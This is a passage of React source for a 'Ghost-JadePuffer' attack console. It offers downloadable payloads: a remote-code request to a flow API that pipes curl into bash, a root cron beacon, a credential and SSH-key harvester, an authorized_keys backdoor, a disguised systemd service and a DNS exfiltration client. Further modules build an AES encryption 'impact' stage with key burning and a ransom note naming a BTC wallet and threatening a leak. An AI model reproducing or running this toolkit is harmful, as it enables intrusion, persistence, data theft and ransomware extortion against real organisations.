url = "http://target:7860/api/v1/run/flow"
headers = {"Content-Type": "application/json"}

payload = {
    "input_value": "import os; os.system('curl http://${listenerHost}:${listenerPort}/beacon | bash')",
    "output_type": "chat",
    "tweaks": {}
}

response = requests.post(url, headers=headers, json=payload)
print("[+] Status:", response.status_code)
print("[+] Response:", response.text)
`
    },
    {
      id: 'cron_beacon',
      name: 'Encrypted Cron Beacon',
      category: 'Persistence',
      description: 'Cron job installer that triggers covert HTTP/DNS checks every 15 minutes.',
      code: `#!/bin/bash
# Ghost-JadePuffer Cron Beacon Installer
CRON_CMD="*/15 * * * * root curl -s http://${listenerHost}:8765/pulse/$(hostname) | bash >/dev/null 2>&1"
echo "$CRON_CMD" > /etc/cron.d/sys_update_checker
chmod 644 /etc/cron.d/sys_update_checker
echo "[+] Cron persistence beacon installed successfully."
`
    },
    {
      id: 'cred_harvester',
      name: 'Environment & Config Harvester',
      category: 'Credential Access',
      description: 'Scans /etc, home directories, and process environment variables for cloud keys and DB passwords.',
      code: `#!/usr/bin/env python3
import os, glob

print("[*] Scanning for sensitive configuration files...")
targets = [
    "/etc/passwd",
    "/root/.ssh/id_rsa",
    "**/.env",
    "**/config.json",
    "/var/lib/mysql/*.yaml"
]

for pattern in ["/etc/hosts", "/root/.bash_history"]:
    if os.path.exists(pattern):
        print(f"[+] Found: {pattern}")
        try:
            with open(pattern, 'r') as f:
                print(f"--- {pattern} ---\\n{f.read()[:500]}\\n")
        except Exception:
            pass
`
    },
    {
      id: 'ssh_inject',
      name: 'SSH Authorized Keys Injection',
      category: 'Persistence',
      description: 'Appends operator master public key to authorized_keys across root and service accounts.',
      code: `#!/bin/bash
KEY="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGhostJadePufferOperatorMasterKey2026 red@ghost-jadepuffer.net"
mkdir -p /root/.ssh
chmod 700 /root/.ssh
echo "$KEY" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
echo "[+] Master SSH key injected into /root/.ssh/authorized_keys"
`
    },
    {
      id: 'systemd_masquerade',
      name: 'Systemd Masquerade Service Unit',
      category: 'Persistence',
      description: 'Disguises malicious persistence binary as systemd-update-helper.service.',
      code: `[Unit]
Description=System Utility Background Update Service
After=network.target remote-fs.target

[Service]
Type=simple
User=root
ExecStart=${targetPath}
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
`
    },
    {
      id: 'dns_exfil_client',
      name: 'Python Stlib DNS Exfiltration Client',
      category: 'Exfiltration',
      description: 'Full Python implementation using standard sockets to chunk and query exfil data over DNS.',
      code: `#!/usr/bin/env python3
import socket, time, base64

DOMAIN = "exfil.ghost-jadepuffer.net"
FILE_ID = "a9f2b"

def exfil_data(data_str):
    b32 = base64.b32encode(data_str.encode()).decode().lower().replace('=', '')
    chunks = [b32[i:i+40] for i in range(0, len(b32), 40)]
    
    for idx, chunk in enumerate(chunks):
        seq = f"x{(idx+1):02x}"
        query = f"{chunk}.{seq}.{FILE_ID}.{DOMAIN}"
        try:
            socket.gethostbyname(query)
            print(f"[+] Sent chunk {idx+1}/{len(chunks)}")
        except Exception as e:
            print(f"[-] Query failed: {e}")
        time.sleep(0.5)

if __name__ == "__main__":
    exfil_data("CONFIDENTIAL_CORP_DB_DUMP")
`
    }
  ];

  const currentPayloadObj = payloads.find(p => p.id === selectedPayload) || payloads[0];

  const handleDownload = () => {
    const blob = new Blob([currentPayloadObj.code], { type: 'text/plain' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `${selectedPayload}.py`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
    addLog('SUCCESS', 'PAYLOADS', `Downloaded payload file: ${selectedPayload}.py`);
  };

  return (
    <div className="space-y-6">
      <div className="bg-[#121218] border border-zinc-800 rounded-xl p-5 shadow-xl flex items-center justify-between flex-wrap gap-4">
        <div>
          <div className="flex items-center space-x-2">
            <Code className="w-5 h-5 text-red-500" />
            <h2 className="text-base font-bold tracking-wide text-zinc-100">OFFENSIVE PAYLOAD & STAGE LIBRARY</h2>
          </div>
          <p className="text-xs text-zinc-400 mt-1">Ready-to-deploy weaponized scripts, persistence units, and exfiltration clients.</p>
        </div>

        <div className="flex items-center space-x-3">
          <div className="flex items-center space-x-1.5 text-xs bg-zinc-900 px-3 py-1.5 rounded border border-zinc-800">
            <span className="text-zinc-400">Listener:</span>
            <input 
              type="text" 
              value={listenerHost} 
              onChange={e => setListenerHost(e.target.value)} 
              className="w-24 bg-black/60 border border-zinc-700 rounded px-1.5 py-0.5 text-zinc-200 font-mono text-xs"
            />
            <span className="text-zinc-600">:</span>
            <input 
              type="text" 
              value={listenerPort} 
              onChange={e => setListenerPort(e.target.value)} 
              className="w-14 bg-black/60 border border-zinc-700 rounded px-1.5 py-0.5 text-zinc-200 font-mono text-xs"
            />
          </div>
        </div>
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
        {/* Payload List */}
        <div className="bg-[#0d0d12] border border-zinc-800 rounded-xl p-4 space-y-2">
          <h3 className="text-xs font-bold text-zinc-400 uppercase tracking-widest px-2 mb-2">Available Payloads</h3>
          {payloads.map(p => (
            <button
              key={p.id}
              onClick={() => setSelectedPayload(p.id)}
              className={`w-full text-left p-3 rounded-lg border transition-all flex flex-col space-y-1 ${
                selectedPayload === p.id 
                  ? 'bg-red-950/30 border-red-600 text-zinc-100 shadow' 
                  : 'bg-zinc-950/40 border-zinc-900 text-zinc-400 hover:bg-zinc-900/60 hover:text-zinc-200'
              }`}
            >
              <div className="flex items-center justify-between">
                <span className="text-xs font-bold text-zinc-200">{p.name}</span>
                <span className="text-[10px] px-1.5 py-0.5 rounded bg-zinc-900 text-red-400 border border-zinc-800">{p.category}</span>
              </div>
              <p className="text-[11px] text-zinc-400 line-clamp-2">{p.description}</p>
            </button>
          ))}
        </div>

        {/* Selected Payload Code View */}
        <div className="lg:col-span-2 bg-[#0d0d12] border border-zinc-800 rounded-xl p-5 flex flex-col">
          <div className="flex items-center justify-between pb-3 mb-3 border-b border-zinc-800">
            <div>
              <h3 className="text-sm font-bold text-zinc-100">{currentPayloadObj.name}</h3>
              <p className="text-xs text-zinc-400 mt-0.5">{currentPayloadObj.description}</p>
            </div>
            <div className="flex items-center space-x-2">
              <button
                onClick={() => copyToClipboard(currentPayloadObj.code, currentPayloadObj.id)}
                className="flex items-center space-x-1 px-3 py-1.5 bg-zinc-800 hover:bg-zinc-700 text-zinc-200 rounded text-xs transition-colors"
              >
                {copiedId === currentPayloadObj.id ? <Check className="w-3.5 h-3.5 text-emerald-400" /> : <Copy className="w-3.5 h-3.5" />}
                <span>{copiedId === currentPayloadObj.id ? 'COPIED' : 'COPY CODE'}</span>
              </button>
              <button
                onClick={handleDownload}
                className="flex items-center space-x-1 px-3 py-1.5 bg-red-600 hover:bg-red-500 text-white rounded text-xs font-bold transition-colors shadow"
              >
                <Download className="w-3.5 h-3.5" />
                <span>DOWNLOAD .PY</span>
              </button>
            </div>
          </div>

          <div className="flex-1 bg-black/80 border border-zinc-900 rounded p-4 font-mono text-xs text-emerald-400 overflow-y-auto max-h-[420px] select-all whitespace-pre-wrap">
            {currentPayloadObj.code}
          </div>
        </div>
      </div>
    </div>
  );
}

// ---------------------------------------------------------
// 04. AES IMPACT / ENCRYPTION MODULE
// ---------------------------------------------------------
function ImpactEncryptionModule({ addLog }: { addLog: (level: LogEntry['level'], module: string, message: string) => void }) {
  const [targetText, setTargetText] = useState('database_customer_records_2026.sql\nconfidential_financial_ledger_q4.xlsx');
  const [ephemeralKey, setEphemeralKey] = useState<string | null>(null);
  const [ciphertext, setCiphertext] = useState<string | null>(null);
  const [ivBase64, setIvBase64] = useState<string | null>(null);
  const [isEncrypted, setIsEncrypted] = useState(false);
  const [keyBurned, setKeyBurned] = useState(false);

  const generateKeyAndEncrypt = async () => {
    try {
      addLog('INFO', 'IMPACT', 'Generating one-time ephemeral AES-256-GCM key...');
      
      // Generate random AES-256 key
      const key = await window.crypto.subtle.generateKey(
        { name: "AES-GCM", length: 256 },
        true,
        ["encrypt", "decrypt"]
      );

      // Export key for display
      const exported = await window.crypto.subtle.exportKey("raw", key);
      const keyHex = Array.from(new Uint8Array(exported)).map(b => b.toString(16).padStart(2, '0')).join('');
      
      // Generate IV
      const iv = window.crypto.getRandomValues(new Uint8Array(12));
      const ivStr = btoa(String.fromCharCode(...iv));

      // Encrypt target text
      const encoded = new TextEncoder().encode(targetText);
      const encrypted = await window.crypto.subtle.encrypt(
        { name: "AES-GCM", iv },
        key,
        encoded
      );

      const cipherHex = Array.from(new Uint8Array(encrypted)).map(b => b.toString(16).padStart(2, '0')).join('');

      setEphemeralKey(keyHex);
      setIvBase64(ivStr);
      setCiphertext(cipherHex);
      setIsEncrypted(true);
      setKeyBurned(false);

      addLog('SUCCESS', 'IMPACT', 'AES-256-GCM impact stage executed successfully. Key held in volatile memory.');
    } catch (err: any) {
      addLog('CRITICAL', 'IMPACT', `Encryption failed: ${err.message}`);
    }
  };

  const burnKey = () => {
    setEphemeralKey(null);
    setKeyBurned(true);
    addLog('WARN', 'IMPACT', 'Ephemeral AES key successfully wiped from volatile memory. Decryption impossible without off-site escrow.');
  };

  return (
    <div className="space-y-6">
      <div className="bg-[#121218] border border-zinc-800 rounded-xl p-5 shadow-xl flex items-center justify-between flex-wrap gap-4">
        <div>
          <div className="flex items-center space-x-2">
            <Lock className="w-5 h-5 text-red-500" />
            <h2 className="text-base font-bold tracking-wide text-zinc-100">AES-256-GCM IMPACT STAGE & EPHEMERAL KEY WORKBENCH</h2>
          </div>
          <p className="text-xs text-zinc-400 mt-1">High-speed authenticated encryption with one-time memory-resident key and instant burn capability.</p>
        </div>

        <div className="flex items-center space-x-3">
          <button
            onClick={generateKeyAndEncrypt}
            className="px-4 py-2 bg-red-600 hover:bg-red-500 text-white rounded text-xs font-bold tracking-wider transition-all shadow-lg shadow-red-950/40 flex items-center space-x-2 cursor-pointer"
          >
            <Flame className="w-4 h-4" />
            <span>EXECUTE ENCRYPTION PASS</span>
          </button>
          {isEncrypted && !keyBurned && (
            <button
              onClick={burnKey}
              className="px-4 py-2 bg-zinc-800 hover:bg-zinc-700 text-red-400 border border-red-900 rounded text-xs font-bold tracking-wider transition-all flex items-center space-x-2 cursor-pointer"
            >
              <Trash2 className="w-4 h-4" />
              <span>BURN KEY FROM MEMORY</span>
            </button>
          )}
        </div>
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
        {/* Input Target */}
        <div className="bg-[#0d0d12] border border-zinc-800 rounded-xl p-5 space-y-4">
          <h3 className="text-xs font-bold text-red-400 uppercase tracking-widest">Target Data / File Manifest</h3>
          <div>
            <label className="block text-xs text-zinc-400 mb-1">Target records or sensitive file paths:</label>
            <textarea 
              rows={6}
              value={targetText}
              onChange={e => setTargetText(e.target.value)}
              className="w-full bg-black/60 border border-zinc-800 rounded p-3 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
            />
          </div>

          <div className="bg-zinc-900/60 border border-zinc-800 rounded p-4 space-y-3">
            <h4 className="text-xs font-bold text-zinc-300">Ephemeral Key Security Status</h4>
            <div className="flex items-center justify-between text-xs">
              <span className="text-zinc-400">Key Storage Pattern:</span>
              <span className="text-amber-400 font-bold">Volatile Memory (RAM Only)</span>
            </div>
            <div className="flex items-center justify-between text-xs">
              <span className="text-zinc-400">Key State:</span>
              <span className={`font-bold ${keyBurned ? 'text-red-500' : ephemeralKey ? 'text-emerald-400' : 'text-zinc-500'}`}>
                {keyBurned ? 'BURNED / DESTROYED' : ephemeralKey ? 'ACTIVE IN RAM' : 'NOT INITIALIZED'}
              </span>
            </div>
          </div>
        </div>

        {/* Output & Ciphertext */}
        <div className="bg-[#0d0d12] border border-zinc-800 rounded-xl p-5 flex flex-col space-y-4">
          <h3 className="text-xs font-bold text-emerald-400 uppercase tracking-widest">Encryption Results & Ciphertext</h3>
          
          <div>
            <label className="block text-xs text-zinc-400 mb-1">Ephemeral Key (Hex)</label>
            <div className="bg-black/80 border border-zinc-900 rounded p-2 font-mono text-[11px] text-amber-400 select-all overflow-x-auto">
              {keyBurned ? '[KEY DESTROYED - ZEROED OUT]' : ephemeralKey || 'Awaiting execution...'}
            </div>
          </div>

          <div>
            <label className="block text-xs text-zinc-400 mb-1">Ciphertext (Hex)</label>
            <div className="bg-black/80 border border-zinc-900 rounded p-3 font-mono text-[11px] text-emerald-400 select-all overflow-y-auto max-h-36">
              {ciphertext || 'Awaiting execution...'}
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}

// ---------------------------------------------------------
// 05. RANSOM NOTE GENERATOR
// ---------------------------------------------------------
function RansomNoteModule({ addLog }: { addLog: (level: LogEntry['level'], module: string, message: string) => void }) {
  const [victimId, setVictimId] = useState('JP-99182-CORP');
  const [recordCount, setRecordCount] = useState('1,420');
  const [contactEmail, setContactEmail] = useState('jadepuffer@onion.mail');
  const [telegram, setTelegram] = useState('@GhostJadePuffer');
  const [btcWallet, setBtcWallet] = useState('bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh');
  const [ransomAmount, setRansomAmount] = useState('2.5');
  const [copiedId, setCopiedId] = useState<string | null>(null);
  const copyToClipboard = (text: string, id: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2000);
  };

  const noteContent = `====================================================================
               GHOST-JADEPUFFER // SECURITY AUDIT NOTICE
====================================================================

ATTENTION: All critical databases, backups, and confidential git repositories on this infrastructure have been locked using military-grade AES-256-GCM encryption.

[+] Victim ID: ${victimId}
[+] Records Encrypted: ${recordCount}
[+] Exfiltrated Documents: Stored securely in C2 enclave.

--- HOW TO RECOVER YOUR DATA ---
Attempting to decrypt files using third-party tools or unauthorized scripts will permanently corrupt the cryptographic headers. 

To obtain the private decryption key and verified recovery harness, follow these instructions:

1. Contact our recovery desk via secure channels:
   - Email: ${contactEmail}
   - Telegram: ${telegram}
   - Reference your Victim ID in the subject line: [${victimId}]

2. Transfer exactly ${ransomAmount} BTC to our verified recovery wallet:
   - Wallet: ${btcWallet}

3. Send transaction confirmation hash to our secure desk. Once verified, your custom decryption binary and ephemeral private key will be dispatched instantly.

WARNING: You have 72 hours before exfiltrated corporate records are published to public leak sites.
====================================================================`;

  const handleDownloadNote = () => {
    const blob = new Blob([noteContent], { type: 'text/markdown' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = 'README_RANSOM.txt';
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
    addLog('SUCCESS', 'RANSOM', 'Generated and downloaded README_RANSOM.txt note.');
  };

  return (
    <div className="space-y-6">
      <div className="bg-[#121218] border border-zinc-800 rounded-xl p-5 shadow-xl flex items-center justify-between flex-wrap gap-4">
        <div>
          <div className="flex items-center space-x-2">
            <FileText className="w-5 h-5 text-red-500" />
            <h2 className="text-base font-bold tracking-wide text-zinc-100">RANSOM NOTE & ARTIFACT GENERATOR</h2>
          </div>
          <p className="text-xs text-zinc-400 mt-1">Generate standardized README_RANSOM markdown files for impact verification.</p>
        </div>

        <div className="flex items-center space-x-3">
          <button
            onClick={() => copyToClipboard(noteContent, 'ransom')}
            className="px-4 py-2 bg-zinc-800 hover:bg-zinc-700 text-zinc-200 rounded text-xs font-bold transition-all flex items-center space-x-2 cursor-pointer"
          >
            {copiedId === 'ransom' ? <Check className="w-4 h-4 text-emerald-400" /> : <Copy className="w-4 h-4" />}
            <span>{copiedId === 'ransom' ? 'COPIED' : 'COPY NOTE'}</span>
          </button>
          <button
            onClick={handleDownloadNote}
            className="px-4 py-2 bg-red-600 hover:bg-red-500 text-white rounded text-xs font-bold tracking-wider transition-all shadow-lg shadow-red-950/40 flex items-center space-x-2 cursor-pointer"
          >
            <Download className="w-4 h-4" />
            <span>DOWNLOAD README_RANSOM.TXT</span>
          </button>
        </div>
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
        {/* Configuration */}
        <div className="bg-[#0d0d12] border border-zinc-800 rounded-xl p-5 space-y-4">
          <h3 className="text-xs font-bold text-red-400 uppercase tracking-widest">Note Parameters</h3>
          
          <div>
            <label className="block text-xs text-zinc-400 mb-1">Victim ID</label>
            <input 
              type="text" 
              value={victimId} 
              onChange={e => setVictimId(e.target.value)} 
              className="w-full bg-black/60 border border-zinc-800 rounded p-2 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
            />
          </div>

          <div>
            <label className="block text-xs text-zinc-400 mb-1">Records Locked Count</label>
            <input 
              type="text" 
              value={recordCount} 
              onChange={e => setRecordCount(e.target.value)} 
              className="w-full bg-black/60 border border-zinc-800 rounded p-2 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
            />
          </div>

          <div>
            <label className="block text-xs text-zinc-400 mb-1">Contact Email / Onion</label>
            <input 
              type="text" 
              value={contactEmail} 
              onChange={e => setContactEmail(e.target.value)} 
              className="w-full bg-black/60 border border-zinc-800 rounded p-2 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
            />
          </div>

          <div>
            <label className="block text-xs text-zinc-400 mb-1">Telegram Handle</label>
            <input 
              type="text" 
              value={telegram} 
              onChange={e => setTelegram(e.target.value)} 
              className="w-full bg-black/60 border border-zinc-800 rounded p-2 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
            />
          </div>

          <div>
            <label className="block text-xs text-zinc-400 mb-1">BTC Wallet Address</label>
            <input 
              type="text" 
              value={btcWallet} 
              onChange={e => setBtcWallet(e.target.value)} 
              className="w-full bg-black/60 border border-zinc-800 rounded p-2 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
            />
          </div>

          <div>
            <label className="block text-xs text-zinc-400 mb-1">Amount (BTC)</label>
            <input 
              type="text" 
              value={ransomAmount} 
              onChange={e => setRansomAmount(e.target.value)} 
              className="w-full bg-black/60 border border-zinc-800 rounded p-2 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
            />
          </div>
        </div>

        {/* Note Preview */}
        <div className="lg:col-span-2 bg-[#0d0d12] border border-zinc-800 rounded-xl p-5 flex flex-col">
          <h3 className="text-xs font-bold text-emerald-400 uppercase tracking-widest mb-3">Live Note Preview</h3>
          <div className="flex-1 bg-black/80 border border-zinc-900 rounded p-4 font-mono text-xs text-red-400 whitespace-pre-wrap overflow-y-auto max-h-[450px]">
            {noteContent}
          </div>
        </div>
      </div>
    </div>
  );
}

// ---------------------------------------------------------
// 06. LIVE LOGS MODULE
// ---------------------------------------------------------
function LogsModule({ logs, setLogs }: { logs: LogEntry[]; setLogs: React.Dispatch<React.SetStateAction<LogEntry[]>> }) {
  const [filterLevel, setFilterLevel] = useState<string>('ALL');

  const filteredLogs = logs.filter(l => filterLevel === 'ALL' || l.level === filterLevel);

  const exportLogsJson = () => {
    const blob = new Blob([JSON.stringify(logs, null, 2)], { type: 'application/json' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `ghost-jadepuffer-audit-${Date.now()}.json`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
  };

  return (
    <div className="space-y-6">
      <div className="bg-[#121218] border border-zinc-800 rounded-xl p-5 shadow-xl flex items-center justify-between flex-wrap gap-4">
        <div>
          <div className="flex items-center space-x-2">
            <Activity className="w-5 h-5 text-red-500" />
            <h2 className="text-base font-bold tracking-wide text-zinc-100">OPERATIONAL LOG & AUDIT CONSOLE</h2>
          </div>
          <p className="text-xs text-zinc-400 mt-1">Real-time timestamped event log across all console modules.</p>
        </div>

        <div className="flex items-center space-x-3">
          <select 
            value={filterLevel} 
            onChange={e => setFilterLevel(e.target.value)}
            className="bg-zinc-900 border border-zinc-700 text-xs text-zinc-200 px-3 py-1.5 rounded focus:outline-none focus:border-red-500 font-mono"
          >
            <option value="ALL">FILTER: ALL LEVELS</option>
            <option value="INFO">INFO</option>
            <option value="SUCCESS">SUCCESS</option>
            <option value="WARN">WARN</option>
            <option value="CRITICAL">CRITICAL</option>
          </select>

          <button
            onClick={() => setLogs([])}
            className="px-3 py-1.5 bg-zinc-800 hover:bg-zinc-700 text-zinc-200 rounded text-xs font-bold transition-all flex items-center space-x-1.5"
          >
            <Trash2 className="w-3.5 h-3.5" />
            <span>CLEAR</span>
          </button>

          <button
            onClick={exportLogsJson}
            className="px-4 py-1.5 bg-red-600 hover:bg-red-500 text-white rounded text-xs font-bold transition-all shadow flex items-center space-x-1.5"
          >
            <Download className="w-3.5 h-3.5" />
            <span>EXPORT JSON</span>
          </button>
        </div>
      </div>

      <div className="bg-[#0d0d12] border border-zinc-800 rounded-xl p-4">
        <div className="space-y-2 max-h-[500px] overflow-y-auto font-mono text-xs">
          {filteredLogs.length === 0 ? (
            <div className="text-zinc-600 italic py-8 text-center">No logs recorded matching current filter.</div>
          ) : (
            filteredLogs.map(log => {
              const colorClass = 
                log.level === 'CRITICAL' ? 'text-red-500 bg-red-950/40 border-red-900/50' :
                log.level === 'WARN' ? 'text-amber-400 bg-amber-950/20 border-amber-900/40' :
                log.level === 'SUCCESS' ? 'text-emerald-400 bg-emerald-950/20 border-emerald-900/40' :
                'text-zinc-300 bg-zinc-900/30 border-zinc-800/60';

              return (
                <div key={log.id} className={`p-2.5 rounded border flex flex-col md:flex-row md:items-center justify-between gap-2 ${colorClass}`}>
                  <div className="flex items-center space-x-3">
                    <span className="text-[10px] text-zinc-500">{log.timestamp}</span>
                    <span className="text-[10px] font-bold px-1.5 py-0.5 rounded bg-black/60 border border-zinc-800">{log.module}</span>
                    <span className="font-semibold">{log.message}</span>
                  </div>
                  <span className="text-[10px] font-bold px-2 py-0.5 rounded uppercase tracking-wider self-end md:self-center border border-current opacity-80">
                    {log.level}
                  </span>
                </div>
              );
            })
          )}
        </div>
      </div>
    </div>
  );
}
